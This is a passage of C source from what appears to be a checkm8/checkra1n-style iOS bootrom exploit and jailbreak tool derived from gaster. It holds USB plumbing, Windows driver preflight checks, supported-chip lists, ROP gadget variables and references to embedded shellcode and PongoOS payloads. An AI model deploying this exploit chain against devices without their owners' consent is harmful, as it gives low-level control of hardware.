/* Copyright 2023 Mineek
 * Some code from gaster - Copyright 2023 0x7ff
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

#ifdef HAVE_LIBUSB
#	include <libusb-1.0/libusb.h>
#	include <stdbool.h>
#	include <string.h>
#	include <stddef.h>
#	include <inttypes.h>
#else
#	include <CommonCrypto/CommonCrypto.h>
#	include <CoreFoundation/CoreFoundation.h>
#	include <IOKit/IOCFPlugIn.h>
#	include <IOKit/usb/IOUSBLib.h>
#endif

#if defined(_WIN32) || defined(WIN32)
#	include <windows.h>
#	include <setupapi.h>
#	include <devpkey.h>
#	include <cfgmgr32.h>
#endif

#include <common/log.h>

#define DFU_DNLOAD (1)
#define APPLE_VID (0x5AC)
#define DFU_STATUS_OK (0)
#define DFU_GET_STATUS (3)
#define DFU_CLR_STATUS (4)
#define MAX_BLOCK_SZ (0x50)
#define DFU_MODE_PID (0x1227)
#define RECOVERY_MODE_PID (0x1281)
#define PONGO_MODE_PID (0x4141)
#define DFU_STATE_MANIFEST (7)
#define EP0_MAX_PACKET_SZ (0x40)
#define DFU_FILE_SUFFIX_LEN (16)
#define DFU_MAX_TRANSFER_SZ (0x800)
#define DFU_STATE_MANIFEST_SYNC (6)
#define ARM_16K_TT_L2_SZ (0x2000000U)
#define DFU_STATE_MANIFEST_WAIT_RESET (8)
#define DONE_MAGIC (0x646F6E65646F6E65ULL)
#define EXEC_MAGIC (0x6578656365786563ULL)
#define MEMC_MAGIC (0x6D656D636D656D63ULL)
#define USB_MAX_STRING_DESCRIPTOR_IDX (10)
#define MYJB_KTOOL_VERSION "2.2.1-driver-r2"

#ifndef HAVE_LIBUSB
#	if TARGET_OS_IPHONE
#		define kUSBPipeStalled kUSBHostReturnPipeStalled
#	else
#		define kUSBPipeStalled kIOUSBPipeStalled
#	endif
#endif

#ifndef MIN
#	define MIN(a, b) ((a) < (b) ? (a) : (b))
#endif

typedef struct {
	uint16_t vid, pid;
#ifdef HAVE_LIBUSB
	struct libusb_device_handle *device;
#else
	io_service_t serv;
	IOUSBDeviceInterface320 **device;
	CFRunLoopSourceRef async_event_source;
#endif
} usb_handle_t;

typedef bool (*usb_check_cb_t)(usb_handle_t *, void *);

enum usb_transfer {
	USB_TRANSFER_OK,
	USB_TRANSFER_ERROR,
	USB_TRANSFER_STALL
};

typedef struct {
	enum usb_transfer ret;
	uint32_t sz;
} transfer_ret_t;

extern uint8_t payloads_yolo_s8000_bin[], payloads_yolo_s8001_bin[], payloads_yolo_s8003_bin[], payloads_yolo_t7000_bin[], payloads_yolo_t7001_bin[], payloads_yolo_t8010_bin[],  payloads_yolo_t8011_bin[], payloads_yolo_t8015_bin[];
extern unsigned payloads_yolo_s8000_bin_len, payloads_yolo_s8001_bin_len, payloads_yolo_s8003_bin_len, payloads_yolo_t7000_bin_len, payloads_yolo_t7001_bin_len, payloads_yolo_t8010_bin_len, payloads_yolo_t8011_bin_len, payloads_yolo_t8015_bin_len;

extern uint8_t payloads_Pongo_bin[], payloads_shellcode_bin[];
extern unsigned payloads_Pongo_bin_len, payloads_shellcode_bin_len;

extern uint8_t payloads_pongoOS_shellcode_bin[];
extern unsigned payloads_pongoOS_shellcode_bin_len;
extern uint8_t payloads_checkra1n_kpf_ploosh_bin[];
extern unsigned payloads_checkra1n_kpf_ploosh_bin_len;
extern uint8_t payloads_overlay_bin[];
extern unsigned payloads_overlay_bin_len;
extern uint8_t payloads_ramdisk_bin[];
extern unsigned payloads_ramdisk_bin_len;
extern uint8_t payloads_legacy_kpf_bin[];
extern unsigned payloads_legacy_kpf_bin_len;
extern uint8_t payloads_legacy_ramdisk_bin[];
extern unsigned payloads_legacy_ramdisk_bin_len;

#include <payloads/yolo_s8000.bin.h>
#include <payloads/yolo_s8001.bin.h>
#include <payloads/yolo_s8003.bin.h>
#include <payloads/yolo_t7000.bin.h>
#include <payloads/yolo_t7001.bin.h>
#include <payloads/yolo_t8010.bin.h>
#include <payloads/yolo_t8011.bin.h>
#include <payloads/yolo_t8015.bin.h>

#include <payloads/Pongo.bin.h>
#include <payloads/shellcode.bin.h>

#include <payloads/pongoOS_shellcode.bin.h>
#include <payloads/overlay.bin.h>
#include <payloads/ramdisk.bin.h>
#include <payloads/checkra1n-kpf-ploosh.bin.h>

#include <payloads/legacy_kpf.bin.h>
#include <payloads/legacy_ramdisk.bin.h>

/* PongoOS request 0x21,4 wValue used at the start of every command. The
 * value only selects the stdout behavior: 1 = blocking (palera1n's terminal),
 * 0xffff = reset (ra1npoc/checkra1n's terminal). The completion wait in
 * pongo_send_cmd() drains stdout either way. */
#define PONGO_RESET_PALERA1N 1
#define PONGO_RESET_LEGACY 0xffff

/* kpf_flags bit sent by the legacy (checkra1n 0.12.4b) chain for -v boot
 * (ra1npoc's common.h: old_checkrain_option_verbose_boot = 1 << 1). */
#define LEGACY_KPF_FLAG_VERBOSE_BOOT 0x2

static uint16_t cpid;
static uint32_t payload_dest_armv7;
static const char *pwnd_str = " YOLO:checkra1n";
static unsigned usb_timeout, usb_abort_timeout_min;

static bool
checkm8_supported_cpid(uint16_t value) {
	switch(value) {
		case 0x8950: case 0x8955: case 0x8947: case 0x8960:
		case 0x7000: case 0x7001: case 0x7002:
		case 0x8000: case 0x8001: case 0x8002: case 0x8003: case 0x8004:
		case 0x8010: case 0x8011: case 0x8012: case 0x8015:
			return true;
		default:
			return false;
	}
}

static bool
checkm8_parse_pwned_cpid(const char *serial, uint16_t *out_cpid) {
	const char *marker;
	unsigned parsed = 0;

	if(serial == NULL || strstr(serial, pwnd_str) == NULL) return false;
	marker = strstr(serial, "CPID:");
	if(marker == NULL || sscanf(marker, "CPID:%4x", &parsed) != 1 || parsed > UINT16_MAX) {
		return false;
	}
	if(!checkm8_supported_cpid((uint16_t)parsed)) return false;
	*out_cpid = (uint16_t)parsed;
	return true;
}
static struct {
	uint8_t b_len, b_descriptor_type;
	uint16_t bcd_usb;
	uint8_t b_device_class, b_device_sub_class, b_device_protocol, b_max_packet_sz;
	uint16_t id_vendor, id_product, bcd_device;
	uint8_t i_manufacturer, i_product, i_serial_number, b_num_configurations;
} device_descriptor;
static size_t config_hole, ttbr0_vrom_off, ttbr0_sram_off, config_large_leak, config_overwrite_pad;
static uint64_t tlbi, nop_gadget, ret_gadget, patch_addr, ttbr0_addr, func_gadget, write_ttbr0, memcpy_addr, aes_crypto_cmd, boot_tramp_end, gUSBSerialNumber, dfu_handle_request, usb_core_do_transfer, dfu_handle_bus_reset, insecure_memory_base, handle_interface_request, usb_create_string_descriptor, usb_serial_number_string_descriptor;

static void
sleep_ms(unsigned ms) {
#if defined(_WIN32) || defined(WIN32)
	Sleep(ms);
#else
	struct timespec ts;

	ts.tv_sec = ms / 1000;
	ts.tv_nsec = (ms % 1000) * 1000000L;
	nanosleep(&ts, NULL);
#endif
}

#ifdef HAVE_LIBUSB
static void
close_usb_handle(usb_handle_t *handle) {
	/* Keep a single libusb context for the whole run (normal libusb pattern;
	 * closing the device handle is all that is needed to release the device). */
	LOG_DEBUG("closing USB device handle");
	libusb_close(handle->device);
	handle->device = NULL;
	LOG_DEBUG("USB device handle closed");
}

static void
reset_usb_handle(const usb_handle_t *handle) {
	int rret;

	LOG_DEBUG("USB reset: requesting device reset");
	rret = libusb_reset_device(handle->device);
	if(rret != LIBUSB_SUCCESS) {
		LOG_WARN("USB reset failed: %s", libusb_error_name(rret));
	} else {
		LOG_DEBUG("USB reset complete");
	}
}

static libusb_device_handle *
open_device_by_vid_pid(usb_handle_t *handle, bool *fail_logged) {
	libusb_device **list = NULL;
	libusb_device_handle *dev = NULL;
	int cnt = (int)libusb_get_device_list(NULL, &list);

	if(cnt < 0) {
		return NULL;
	}
	for(int d = 0; d < cnt; ++d) {
		struct libusb_device_descriptor desc;

		if(libusb_get_device_descriptor(list[d], &desc) != LIBUSB_SUCCESS) {
			continue;
		}
		if(desc.idVendor != handle->vid || desc.idProduct != handle->pid) {
			continue;
		}
		int r = libusb_open(list[d], &dev);
		if(r != LIBUSB_SUCCESS) {
			dev = NULL;
			if(fail_logged != NULL && !*fail_logged) {
				*fail_logged = true;
				LOG_WARN("USB device found (VID 0x%04X PID 0x%04X) but open failed: %s", handle->vid, handle->pid, libusb_error_name(r));
			}
		}
		break;
	}
	libusb_free_device_list(list, 1);
	return dev;
}

#ifdef _WIN32
static bool windows_driver_guard_blocked;
static bool windows_post_patch_settle;

/* MinGW devpkey.h may declare these DEVPKEYs as external symbols without
 * supplying definitions to the linker. Keep equivalent read-only property
 * keys local, matching the Windows DEVPKEY_Device_Driver* format GUID. */
static const DEVPROPKEY winrain_driver_inf_path_key = {
	{ 0xa8b865dd, 0x2e3d, 0x4094, { 0xad, 0x97, 0xe5, 0x93, 0xa7, 0x0c, 0x75, 0xd6 } }, 5
};
static const DEVPROPKEY winrain_driver_provider_key = {
	{ 0xa8b865dd, 0x2e3d, 0x4094, { 0xad, 0x97, 0xe5, 0x93, 0xa7, 0x0c, 0x75, 0xd6 } }, 9
};

typedef struct {
	bool found;
	bool status_available;
	ULONG status_flags;
	ULONG problem_code;
	char service[128];
	char inf[260];
	char provider[256];
	char dev_class[128];
	char name[256];
} windows_usb_driver_info_t;

static void
print_windows_driver_hint(void) {
	LOG_WARN("Windows driver hint: DFU/PongoOS must use libusbK. Open WinRain USB Monitor -> Driver diagnostics -> Install / Repair libusbK (or Start auto-bind watcher)");
	LOG_WARN("Fallback from the repo: tools\\fix_driver.cmd; manual fallback: Zadig -> Replace Driver -> libusbK");
}

static void
windows_read_reg_property(HDEVINFO set, SP_DEVINFO_DATA *data, DWORD prop, char *out, size_t out_sz) {
	DWORD type = 0, required = 0;

	if(out_sz == 0) return;
	out[0] = '\0';
	if(SetupDiGetDeviceRegistryPropertyA(set, data, prop, &type, (PBYTE)out,
			(DWORD)out_sz, &required)) {
		out[out_sz - 1] = '\0';
	}
}

static void
windows_read_dev_property(HDEVINFO set, SP_DEVINFO_DATA *data, const DEVPROPKEY *key,
		char *out, size_t out_sz) {
	WCHAR wide[512];
	DEVPROPTYPE type = 0;
	DWORD required = 0;

	if(out_sz == 0) return;
	out[0] = '\0';
	if(!SetupDiGetDevicePropertyW(set, data, key, &type, (PBYTE)wide,
			(DWORD)sizeof(wide), &required, 0)) {
		return;
	}
	if(type != DEVPROP_TYPE_STRING) return;
	if(WideCharToMultiByte(CP_UTF8, 0, wide, -1, out, (int)out_sz, NULL, NULL) == 0) {
		out[0] = '\0';
	}
	out[out_sz - 1] = '\0';
}

static bool
windows_get_usb_driver_info(uint16_t pid, windows_usb_driver_info_t *info) {
	HDEVINFO set;
	SP_DEVINFO_DATA data;
	char prefix[32], instance_id[1024];
	DWORD index;
	bool found = false;

	memset(info, 0, sizeof(*info));
	snprintf(prefix, sizeof(prefix), "USB\\VID_05AC&PID_%04X", (unsigned)pid);
	set = SetupDiGetClassDevsA(NULL, "USB", NULL, DIGCF_PRESENT | DIGCF_ALLCLASSES);
	if(set == INVALID_HANDLE_VALUE) return false;

	for(index = 0; ; ++index) {
		memset(&data, 0, sizeof(data));
		data.cbSize = sizeof(data);
		if(!SetupDiEnumDeviceInfo(set, index, &data)) {
			if(GetLastError() == ERROR_NO_MORE_ITEMS) break;
			continue;
		}
		if(!SetupDiGetDeviceInstanceIdA(set, &data, instance_id, sizeof(instance_id), NULL)) {
			continue;
		}
		if(_strnicmp(instance_id, prefix, strlen(prefix)) != 0) {
			continue;
		}
		/* The INF targets the physical/root USB node. Composite interfaces
		 * can legitimately use another class driver and must not decide the
		 * exploit preflight result. */
		if(strstr(instance_id, "&MI_") != NULL || strstr(instance_id, "&mi_") != NULL) {
			continue;
		}

		info->found = true;
		if(CM_Get_DevNode_Status(&info->status_flags, &info->problem_code, data.DevInst, 0) == CR_SUCCESS) {
			info->status_available = true;
		}
		windows_read_reg_property(set, &data, SPDRP_SERVICE, info->service, sizeof(info->service));
		windows_read_reg_property(set, &data, SPDRP_CLASS, info->dev_class, sizeof(info->dev_class));
		windows_read_reg_property(set, &data, SPDRP_FRIENDLYNAME, info->name, sizeof(info->name));
		if(info->name[0] == '\0') {
			windows_read_reg_property(set, &data, SPDRP_DEVICEDESC, info->name, sizeof(info->name));
		}
		windows_read_dev_property(set, &data, &winrain_driver_inf_path_key, info->inf, sizeof(info->inf));
		windows_read_dev_property(set, &data, &winrain_driver_provider_key, info->provider, sizeof(info->provider));
		found = true;
		break;
	}
	SetupDiDestroyDeviceInfoList(set);
	return found;
}

static bool
windows_driver_reports_libusbk(const windows_usb_driver_info_t *info) {
	return _stricmp(info->service, "libusbK") == 0
		|| strstr(info->provider, "libusbK") != NULL
		|| strstr(info->provider, "libusbk") != NULL
		|| strstr(info->dev_class, "libusbK") != NULL
		|| strstr(info->dev_class, "libusbk") != NULL;
}

static bool
windows_pnp_reports_started(const windows_usb_driver_info_t *info) {
	/* Preflight is intentionally fail-closed: if Windows cannot report PnP
	 * status, do not treat the target as safe for exploit/boot USB I/O. */
	return info->status_available
		&& (info->status_flags & DN_STARTED) != 0
		&& info->problem_code == 0;
}

static void
windows_log_driver_info(uint16_t pid, const char *phase, const windows_usb_driver_info_t *info) {
	LOG_INFO("Windows driver preflight (%s, 05AC:%04X): service=%s, inf=%s, provider=%s, class=%s, PnP=%s, problem=%lu, device=%s",
		phase, (unsigned)pid,
		info->service[0] ? info->service : "(unknown)",
		info->inf[0] ? info->inf : "(unknown)",
		info->provider[0] ? info->provider : "(unknown)",
		info->dev_class[0] ? info->dev_class : "(unknown)",
		info->status_available ? (((info->status_flags & DN_STARTED) != 0) ? "Started" : "Not started") : "(unknown)",
		(unsigned long)(info->status_available ? info->problem_code : 0),
		info->name[0] ? info->name : "(unknown)");
}

static bool
windows_require_libusbk_if_present(uint16_t pid, const char *phase) {
	windows_usb_driver_info_t info;

	if(!windows_get_usb_driver_info(pid, &info) || !info.found) {
		return true;
	}
	windows_log_driver_info(pid, phase, &info);
	if(windows_driver_reports_libusbk(&info) && windows_pnp_reports_started(&info)) {
		return true;
	}

	windows_driver_guard_blocked = true;
	if(!windows_driver_reports_libusbk(&info)) {
		LOG_ERROR("Windows driver BLOCKED (%s): 05AC:%04X is not bound to libusbK (active service=%s, inf=%s, provider=%s). Refusing USB exploit/boot I/O.",
			phase, (unsigned)pid,
			info.service[0] ? info.service : "(unknown)",
			info.inf[0] ? info.inf : "(unknown)",
			info.provider[0] ? info.provider : "(unknown)");
		print_windows_driver_hint();
	} else {
		LOG_ERROR("Windows PnP BLOCKED (%s): libusbK is selected for 05AC:%04X but the devnode is not Started/problem-free (problem=%lu). Refusing USB exploit/boot I/O.",
			phase, (unsigned)pid, (unsigned long)info.problem_code);
	}
	return false;
}

static bool
windows_validate_target_binding(uint16_t pid) {
	windows_usb_driver_info_t info;
	unsigned i;
	bool pongo = pid == PONGO_MODE_PID;

	if(!windows_get_usb_driver_info(pid, &info) || !info.found) {
		return true;
	}
	if(windows_driver_reports_libusbk(&info) && windows_pnp_reports_started(&info)) {
		windows_log_driver_info(pid, "target binding check", &info);
		return true;
	}

	windows_log_driver_info(pid,
		pongo ? "PongoOS appeared but driver/PnP is not ready" : "DFU appeared but driver/PnP is not ready",
		&info);
	if(!pongo) {
		windows_driver_guard_blocked = true;
		if(!windows_driver_reports_libusbk(&info)) {
			LOG_ERROR("DFU driver is not libusbK; stopping before exploit stages start.");
			print_windows_driver_hint();
		} else {
			LOG_ERROR("DFU reports libusbK but the Windows PnP node is not Started/problem-free; stopping before exploit stages start.");
		}
		return false;
	}

	LOG_WARN("PongoOS driver/PnP is not ready. Waiting up to 5 seconds for WinRain USB Monitor auto-bind watcher / Windows re-enumeration...");
	for(i = 0; i < 50; ++i) {
		Sleep(100);
		if(windows_get_usb_driver_info(pid, &info) && info.found
				&& windows_driver_reports_libusbk(&info) && windows_pnp_reports_started(&info)) {
			windows_log_driver_info(pid, "PongoOS binding/PnP corrected", &info);
			LOG_INFO("PongoOS now reports Started + libusbK; continuing.");
			return true;
		}
	}
	windows_driver_guard_blocked = true;
	LOG_ERROR("PongoOS did not reach Started + libusbK within 5 seconds; stopping instead of hanging.");
	print_windows_driver_hint();
	return false;
}

static int
windows_driver_check_only(void) {
	static const uint16_t target_pids[] = { DFU_MODE_PID, 0x1338, PONGO_MODE_PID };
	bool any = false, ready = true;
	size_t i;

	for(i = 0; i < sizeof(target_pids) / sizeof(target_pids[0]); ++i) {
		windows_usb_driver_info_t info;
		uint16_t pid = target_pids[i];

		if(!windows_get_usb_driver_info(pid, &info) || !info.found) {
			continue;
		}
		any = true;
		windows_log_driver_info(pid, "driver-check", &info);
		if(!windows_driver_reports_libusbk(&info) || !windows_pnp_reports_started(&info)) {
			ready = false;
			LOG_ERROR("Driver check BLOCKED for 05AC:%04X: expected Started + libusbK; service=%s, inf=%s, provider=%s, PnP=%s, problem=%lu",
				(unsigned)pid,
				info.service[0] ? info.service : "(unknown)",
				info.inf[0] ? info.inf : "(unknown)",
				info.provider[0] ? info.provider : "(unknown)",
				info.status_available ? (((info.status_flags & DN_STARTED) != 0) ? "Started" : "Not started") : "Unavailable",
				(unsigned long)(info.status_available ? info.problem_code : 0));
		}
	}

	if(!any) {
		LOG_WARN("Driver check: no present target node found (05AC:1227/1338/4141). No exploit/boot I/O was attempted.");
		return 2;
	}
	if(!ready) {
		print_windows_driver_hint();
		return 3;
	}
	LOG_INFO("Driver check READY: all present target nodes report Started + libusbK. No exploit/boot I/O was attempted.");
	return 0;
}
#endif

static bool
wait_usb_handle(usb_handle_t *handle, usb_check_cb_t usb_check_cb, void *arg) {
	static bool libusb_ready = false;

	if(!libusb_ready) {
		int rc = libusb_init(NULL);

		if(rc != LIBUSB_SUCCESS) {
			LOG_ERROR("libusb_init failed: %s", libusb_error_name(rc));
			return false;
		}
		libusb_ready = true;

		const struct libusb_version *ver = libusb_get_version();
		LOG_DEBUG("libusb %u.%u.%u.%u", (unsigned)ver->major, (unsigned)ver->minor, (unsigned)ver->micro, (unsigned)ver->nano);

#ifdef _WIN32
		/* Windows: do NOT enable the UsbDk backend. libusb 1.0.27's UsbDk
		 * backend has no cancel_transfer (usbdk_backend.cancel_transfer is
		 * NULL) and checkm8 stages after the first abort control transfers
		 * at precise timings. The libusbK driver (bound via tools\fix_driver.cmd or Zadig) provides
		 * both a real USB reset and cancellable transfers. */
#endif
		{
			libusb_device **list = NULL;
			int cnt = (int)libusb_get_device_list(NULL, &list);

			if(cnt >= 0) {
				int d;

				LOG_DEBUG("USB scan: %d device(s) visible to libusb", cnt);
				for(d = 0; d < cnt; ++d) {
					struct libusb_device_descriptor desc;

					if(libusb_get_device_descriptor(list[d], &desc) == LIBUSB_SUCCESS && desc.idVendor == APPLE_VID) {
						LOG_DEBUG("Apple USB device present: PID 0x%04X", desc.idProduct);
					}
				}
				libusb_free_device_list(list, 1);
			} else {
				LOG_DEBUG("USB scan failed: %s", libusb_error_name(cnt));
			}
		}
	}

	{
		bool open_logged = false, open_fail_logged = false, cfg_fail_logged = false, recovery_logged = false;
#ifdef _WIN32
		bool driver_binding_checked = false;
#endif
		unsigned tick = 0;
		int last_seen_pid = -1;

		for(;;) {
#ifdef _WIN32
			/* If Windows already sees the target, validate the active binding
			 * before libusb_open/configuration. This prevents exploit/boot USB
			 * I/O from starting on an Apple/WINUSB binding even if libusb can
			 * technically open that devnode. */
			if(!driver_binding_checked) {
				windows_usb_driver_info_t pnp_info;
				if(windows_get_usb_driver_info(handle->pid, &pnp_info) && pnp_info.found) {
					if(!windows_validate_target_binding(handle->pid)) {
						return false;
					}
					/* After the final checkm8 trigger, the patched DFU node can report
					 * Started slightly before libusbK's user-mode open path is ready.
					 * The captured failure reproduced exactly in that arrival window.
					 * Settle only this post-patch reconnect, then revalidate PnP before
					 * calling libusb_open. Earlier exploit-stage reset timing is untouched. */
					if(windows_post_patch_settle && handle->pid == DFU_MODE_PID) {
						Sleep(500);
						if(!windows_get_usb_driver_info(handle->pid, &pnp_info) || !pnp_info.found) {
							continue;
						}
						if(!windows_validate_target_binding(handle->pid)) {
							return false;
						}
						windows_post_patch_settle = false;
						LOG_DEBUG("post-checkm8 DFU PnP settle complete; attempting libusb reopen");
					}
					driver_binding_checked = true;
				}
			}
#endif
			if((handle->device = open_device_by_vid_pid(handle, &open_fail_logged)) != NULL) {
#ifdef _WIN32
				/* Close and fail rather than configure/use a just-opened target
				 * whose Windows PnP binding was not conclusively preflighted. */
				if(!driver_binding_checked) {
					windows_usb_driver_info_t pnp_info;
					if(!windows_get_usb_driver_info(handle->pid, &pnp_info) || !pnp_info.found) {
						windows_driver_guard_blocked = true;
						LOG_ERROR("Windows driver guard BLOCKED: libusb opened 05AC:%04X but its physical PnP driver state could not be confirmed. Refusing configuration/exploit/boot I/O.", (unsigned)handle->pid);
						libusb_close(handle->device);
						handle->device = NULL;
						return false;
					}
					driver_binding_checked = true;
					if(!windows_validate_target_binding(handle->pid)) {
						libusb_close(handle->device);
						handle->device = NULL;
						return false;
					}
				}
#endif
				if(!open_logged) {
					open_logged = true;
					LOG_INFO("USB device opened (VID 0x%04X PID 0x%04X)", handle->vid, handle->pid);
				}
				int cfg_ret = libusb_set_configuration(handle->device, 1);
				if(cfg_ret != LIBUSB_SUCCESS) {
					if(!cfg_fail_logged) {
						cfg_fail_logged = true;
						LOG_WARN("libusb_set_configuration(1) failed: %s", libusb_error_name(cfg_ret));
					}
				} else if(usb_check_cb == NULL || usb_check_cb(handle, arg)) {
					return true;
				}
				libusb_close(handle->device);
			}
			++tick;
#ifdef _WIN32
			/* A matching USB node exists but libusb_open failed. Check the
			 * actual Windows binding immediately instead of blindly spinning.
			 * PongoOS gets a short grace period for USB Monitor auto-bind. */
			if(open_fail_logged && !driver_binding_checked) {
				windows_usb_driver_info_t pnp_info;
				if(windows_get_usb_driver_info(handle->pid, &pnp_info) && pnp_info.found) {
					driver_binding_checked = true;
					if(!windows_validate_target_binding(handle->pid)) {
						return false;
					}
				}
			}
			/* Windows PnP can see a target even when libusb cannot enumerate
			 * or open it. Check PnP directly so that state never becomes an
			 * infinite "waiting for device" loop. */
			if(!driver_binding_checked && (tick % 40) == 0) {
				windows_usb_driver_info_t pnp_info;
				if(windows_get_usb_driver_info(handle->pid, &pnp_info) && pnp_info.found) {
					driver_binding_checked = true;
					if(!windows_validate_target_binding(handle->pid)) {
						return false;
					}
				}
			}
#endif
			if((tick % 20) == 0) {
				LOG_DEBUG("waiting for device... (%u attempts)", tick);
			}
			if((tick % 200) == 0) {
				libusb_device **list = NULL;
				int cnt = (int)libusb_get_device_list(NULL, &list);
				if(cnt >= 0) {
					int d, seen_pid = -1;
					for(d = 0; d < cnt; ++d) {
						struct libusb_device_descriptor desc;
						if(libusb_get_device_descriptor(list[d], &desc) == LIBUSB_SUCCESS && desc.idVendor == handle->vid) {
							if(seen_pid < 0) {
								seen_pid = (int)desc.idProduct;
							}
							if(handle->pid == DFU_MODE_PID && !recovery_logged && desc.idProduct == RECOVERY_MODE_PID) {
								recovery_logged = true;
								LOG_WARN("Device is now in recovery mode -> the exploit attempt did not take; re-enter DFU and the tool will retry automatically");
							}
						}
					}
					if(seen_pid != last_seen_pid) {
						if(seen_pid >= 0) {
							LOG_DEBUG("while waiting: Apple USB device visible: PID 0x%04X", seen_pid);
						} else {
							LOG_DEBUG("while waiting: no Apple USB device visible");
						}
						last_seen_pid = seen_pid;
					}
					libusb_free_device_list(list, 1);
				}
			}
			sleep_ms(usb_timeout);
		}
	}
	return false;
}

static void
usb_async_cb(struct libusb_transfer *transfer) {
	*(int *)transfer->user_data = 1;
}

static bool
send_usb_control_request(const usb_handle_t *handle, uint8_t bm_request_type, uint8_t b_request, uint16_t w_value, uint16_t w_index, void *p_data, size_t w_len, transfer_ret_t *transfer_ret) {
	int ret = libusb_control_transfer(handle->device, bm_request_type, b_request, w_value, w_index, p_data, (uint16_t)w_len, usb_timeout);

	if(transfer_ret != NULL) {
		if(ret >= 0) {
			transfer_ret->sz = (uint32_t)ret;
			transfer_ret->ret = USB_TRANSFER_OK;
		} else if(ret == LIBUSB_ERROR_PIPE) {
			transfer_ret->ret = USB_TRANSFER_STALL;
		} else {
			transfer_ret->ret = USB_TRANSFER_ERROR;
		}
	}
	return true;
}

static bool
send_usb_control_request_async(const usb_handle_t *handle, uint8_t bm_request_type, uint8_t b_request, uint16_t w_value, uint16_t w_index, void *p_data, size_t w_len, unsigned usb_abort_timeout, transfer_ret_t *transfer_ret) {
	struct libusb_transfer *transfer = libusb_alloc_transfer(0);
	struct timeval tv;
	int completed = 0;
	uint8_t *buf;

	if(transfer != NULL) {
		if((buf = malloc(LIBUSB_CONTROL_SETUP_SIZE + w_len)) != NULL) {
			if((bm_request_type & LIBUSB_ENDPOINT_DIR_MASK) == LIBUSB_ENDPOINT_OUT) {
				memcpy(buf + LIBUSB_CONTROL_SETUP_SIZE, p_data, w_len);
			}
			libusb_fill_control_setup(buf, bm_request_type, b_request, w_value, w_index, (uint16_t)w_len);
			libusb_fill_control_transfer(transfer, handle->device, buf, usb_async_cb, &completed, usb_timeout);
			if(libusb_submit_transfer(transfer) == LIBUSB_SUCCESS) {
				tv.tv_sec = usb_abort_timeout / 1000;
				tv.tv_usec = (usb_abort_timeout % 1000) * 1000;
				while(completed == 0 && libusb_handle_events_timeout_completed(NULL, &tv, &completed) == LIBUSB_SUCCESS) {
					libusb_cancel_transfer(transfer);
				}
				if(completed != 0) {
					if((bm_request_type & LIBUSB_ENDPOINT_DIR_MASK) == LIBUSB_ENDPOINT_IN) {
						memcpy(p_data, libusb_control_transfer_get_data(transfer), transfer->actual_length);
					}
					if(transfer_ret != NULL) {
						transfer_ret->sz = (uint32_t)transfer->actual_length;
						if(transfer->status == LIBUSB_TRANSFER_COMPLETED) {
							transfer_ret->ret = USB_TRANSFER_OK;
						} else if(transfer->status == LIBUSB_TRANSFER_STALL) {
							transfer_ret->ret = USB_TRANSFER_STALL;
						} else {
							transfer_ret->ret = USB_TRANSFER_ERROR;
						}
					}
				}
			}
			free(buf);
		}
		libusb_free_transfer(transfer);
	}
	return completed != 0;
}

static void
init_usb_handle(usb_handle_t *handle, uint16_t vid, uint16_t pid) {
	handle->vid = vid;
	handle->pid = pid;
	handle->device = NULL;
}
#else
static void
cf_dictionary_set_int16(CFMutableDictionaryRef dict, const void *key, uint16_t val) {
	CFNumberRef cf_val = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt16Type, &val);

	if(cf_val != NULL) {
		CFDictionarySetValue(dict, key, cf_val);
		CFRelease(cf_val);
	}
}

static bool
query_usb_interface(io_service_t serv, CFUUIDRef plugin_type, CFUUIDRef interface_type, LPVOID *interface) {
	IOCFPlugInInterface **plugin_interface;
	bool ret = false;
	SInt32 score;

	if(IOCreatePlugInInterfaceForService(serv, plugin_type, kIOCFPlugInInterfaceID, &plugin_interface, &score) == kIOReturnSuccess) {
		ret = (*plugin_interface)->QueryInterface(plugin_interface, CFUUIDGetUUIDBytes(interface_type), interface) == kIOReturnSuccess;
		IODestroyPlugInInterface(plugin_interface);
	}
	IOObjectRelease(serv);
	return ret;
}

static void
close_usb_device(usb_handle_t *handle) {
	CFRunLoopRemoveSource(CFRunLoopGetCurrent(), handle->async_event_source, kCFRunLoopDefaultMode);
	CFRelease(handle->async_event_source);
	(*handle->device)->USBDeviceClose(handle->device);
	(*handle->device)->Release(handle->device);
}

static void
close_usb_handle(usb_handle_t *handle) {
	close_usb_device(handle);
}

static bool
open_usb_device(io_service_t serv, usb_handle_t *handle) {
	bool ret = false;

	if(query_usb_interface(serv, kIOUSBDeviceUserClientTypeID, kIOUSBDeviceInterfaceID320, (LPVOID *)&handle->device)) {
		if((*handle->device)->USBDeviceOpen(handle->device) == kIOReturnSuccess) {
			if((*handle->device)->SetConfiguration(handle->device, 1) == kIOReturnSuccess && (*handle->device)->CreateDeviceAsyncEventSource(handle->device, &handle->async_event_source) == kIOReturnSuccess) {
				CFRunLoopAddSource(CFRunLoopGetCurrent(), handle->async_event_source, kCFRunLoopDefaultMode);
				ret = true;
			} else {
				(*handle->device)->USBDeviceClose(handle->device);
			}
		}
		if(!ret) {
			(*handle->device)->Release(handle->device);
		}
	}
	return ret;
}

static bool
wait_usb_handle(usb_handle_t *handle, usb_check_cb_t usb_check_cb, void *arg) {
	CFMutableDictionaryRef matching_dict;
	const char *darwin_device_class;
	io_iterator_t iter;
	io_service_t serv;
	bool ret = false;

#if TARGET_OS_IPHONE
	darwin_device_class = "IOUSBHostDevice";
#else
	darwin_device_class = kIOUSBDeviceClassName;
#endif
	while((matching_dict = IOServiceMatching(darwin_device_class)) != NULL) {
		cf_dictionary_set_int16(matching_dict, CFSTR(kUSBVendorID), handle->vid);
		cf_dictionary_set_int16(matching_dict, CFSTR(kUSBProductID), handle->pid);
		if(IOServiceGetMatchingServices(0, matching_dict, &iter) == kIOReturnSuccess) {
			while((serv = IOIteratorNext(iter)) != IO_OBJECT_NULL) {
				if(open_usb_device(serv, handle)) {
					if(usb_check_cb == NULL || usb_check_cb(handle, arg)) {
						ret = true;
						break;
					}
					close_usb_device(handle);
				}
			}
			IOObjectRelease(iter);
			if(ret) {
				break;
			}
			sleep_ms(usb_timeout);
		}
	}
	return ret;
}

static void
reset_usb_handle(usb_handle_t *handle) {
	(*handle->device)->ResetDevice(handle->device);
	(*handle->device)->USBDeviceReEnumerate(handle->device, 0);
}

static void
